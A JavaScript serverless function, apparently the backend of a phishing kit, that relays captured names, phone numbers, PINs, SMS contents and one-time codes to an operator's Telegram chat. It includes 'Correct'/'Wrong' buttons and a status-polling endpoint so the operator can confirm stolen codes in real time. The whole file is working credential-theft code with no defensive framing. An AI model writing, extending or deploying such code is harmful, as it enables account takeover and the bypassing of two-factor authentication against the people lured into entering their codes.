// In-memory session store (Vercel: one function instance may serve the request)
// For production-grade persistence, swap with Vercel KV, but this works for a single-session flow.
const sessions = globalThis.__tg_sessions || (globalThis.__tg_sessions = {});

module.exports = async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'GET, POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

  if (req.method === 'OPTIONS') return res.status(200).end();

  const BOT_TOKEN = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
  const CHAT_ID = (process.env.TELEGRAM_CHAT_ID || '').trim();

  // ---------- TEST ENDPOINT ----------
  if (req.method === 'GET' && req.query && req.query.test) {
    if (!BOT_TOKEN || !CHAT_ID) {
      return res.status(500).json({ ok: false, error: 'Missing env vars', hasToken: !!BOT_TOKEN, hasChatId: !!CHAT_ID });
    }
    try {
      const tgRes = await fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: '✅ TEST OK from Vercel — your Telegram bot is connected!' })
      });
      const data = await tgRes.json();
      return res.status(tgRes.ok ? 200 : 502).json({ ok: !!(data && data.ok), telegram: data });
    } catch (err) {
      return res.status(500).json({ ok: false, error: err.message });
    }
  }

  // ---------- STATUS POLLING ----------
  if (req.method === 'GET' && req.query && req.query.status) {
    const sid = String(req.query.status);
    const s = sessions[sid];
    if (!s) return res.status(200).json({ ok: true, status: 'pending' });
    return res.status(200).json({ ok: true, status: s.status });
  }

  if (req.method !== 'POST') return res.status(405).json({ ok: false, error: 'Method not allowed' });
  if (!BOT_TOKEN || !CHAT_ID) return res.status(500).json({ ok: false, error: 'Missing env vars' });

  // ---------- READ BODY ----------
  let raw = '';
  try {
    if (typeof req.body === 'string') raw = req.body;
    else if (req.body && typeof req.body === 'object') raw = JSON.stringify(req.body);
    else {
      raw = await new Promise(function (resolve, reject) {
        let data = '';
        req.on('data', function (chunk) { data += chunk; });
        req.on('end', function () { resolve(data); });
        req.on('error', reject);
      });
    }
  } catch (err) {
    return res.status(400).json({ ok: false, error: 'Could not read body' });
  }

  let payload = {};
  try { payload = raw ? JSON.parse(raw) : {}; }
  catch (e) { return res.status(400).json({ ok: false, error: 'Invalid JSON' }); }

  // ---------- VERIFICATION REQUEST ----------
  if (payload.action === 'verification') {
    const sid = payload.sessionId;
    const kind = payload.kind;
    const fields = payload.fields || {};
    if (!sid || !kind) return res.status(400).json({ ok: false, error: 'Missing sessionId or kind' });

    sessions[sid] = { status: 'pending', kind: kind, created: Date.now() };

    const name = fields.name || 'N/A';
    const phone = fields.phone || 'N/A';
    let text = '';
    let keyboard = {
      inline_keyboard: [
        [
          { text: '✅ Correct', callback_data: 'correct|' + sid },
          { text: '❌ Wrong', callback_data: 'wrong|' + sid }
        ]
      ]
    };

    if (kind === 'pin') {
      text =
        '🔐 *PIN VERIFICATION*\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*Name:* ' + name + '\n' +
        '*Phone:* ' + phone + '\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*PIN:* ' + (fields.pin || '') + '\n' +
        '*Status:* Pending ⏳\n' +
        '━━━━━━━━━━━━━━━━━━━';
    } else if (kind === 'sms') {
      const safeSms = String(fields.sms || '').replace(/```/g, "'''");
      text =
        '📩 *SMS VERIFICATION*\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*Name:* ' + name + '\n' +
        '*Phone:* ' + phone + '\n' +
        '*PIN:* ' + (fields.pin || '') + '\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*SMS Content:*\n```\n' + safeSms + '\n```\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*Status:* Pending ⏳';
    } else if (kind === 'otp') {
      text =
        '🔑 *OTP CODE VERIFICATION*\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*Name:* ' + name + '\n' +
        '*Phone:* ' + phone + '\n' +
        '━━━━━━━━━━━━━━━━━━━\n' +
        '*Code:* ' + (fields.otp || '') + '\n' +
        '*Attempt:* ' + (fields.attempt || 1) + '\n' +
        '━━━━━━━━━━━━━━━━━━━';
    }

    try {
      const tgRes = await fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: text,
          parse_mode: 'Markdown',
          reply_markup: keyboard
        })
      });
      const data = await tgRes.json();
      if (!tgRes.ok || !data.ok) return res.status(502).json({ ok: false, telegram: data });
      return res.status(200).json({ ok: true, sessionId: sid, telegram: data });
    } catch (err) {
      return res.status(500).json({ ok: false, error: err.message });
    }
  }

  // ---------- ADMIN DECISION (from webhook) ----------
  if (payload.action === 'decision') {
    const sid = payload.sessionId;
    const decision = payload.decision; // 'correct' or 'wrong'
    if (!sid || !decision) return res.status(400).json({ ok: false, error: 'Missing fields' });
    if (sessions[sid]) {
      sessions[sid].status = decision;
    } else {
      sessions[sid] = { status: decision, created: Date.now() };
    }
    return res.status(200).json({ ok: true });
  }

  // ---------- PLAIN MESSAGE SEND ----------
  let text = payload.text ? String(payload.text) : '';
  if (!text) return res.status(400).json({ ok: false, error: 'No text' });
  if (text.length > 4096) text = text.slice(0, 4093) + '...';

  const parseMode = payload.parse_mode || null;
  const tgUrl = 'https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage';
  const attempts = parseMode
    ? [{ parse_mode: parseMode, text: text }, { text: text }]
    : [{ text: text }];

  let lastResult = null;
  for (let i = 0; i < attempts.length; i++) {
    try {
      const body = { chat_id: CHAT_ID, text: attempts[i].text };
      if (attempts[i].parse_mode) body.parse_mode = attempts[i].parse_mode;
      const tgRes = await fetch(tgUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body)
      });
      const data = await tgRes.json();
      lastResult = data;
      if (tgRes.ok && data && data.ok) return res.status(200).json({ ok: true, telegram: data });
    } catch (err) { /* continue */ }
  }
  return res.status(502).json({ ok: false, telegram: lastResult });
};
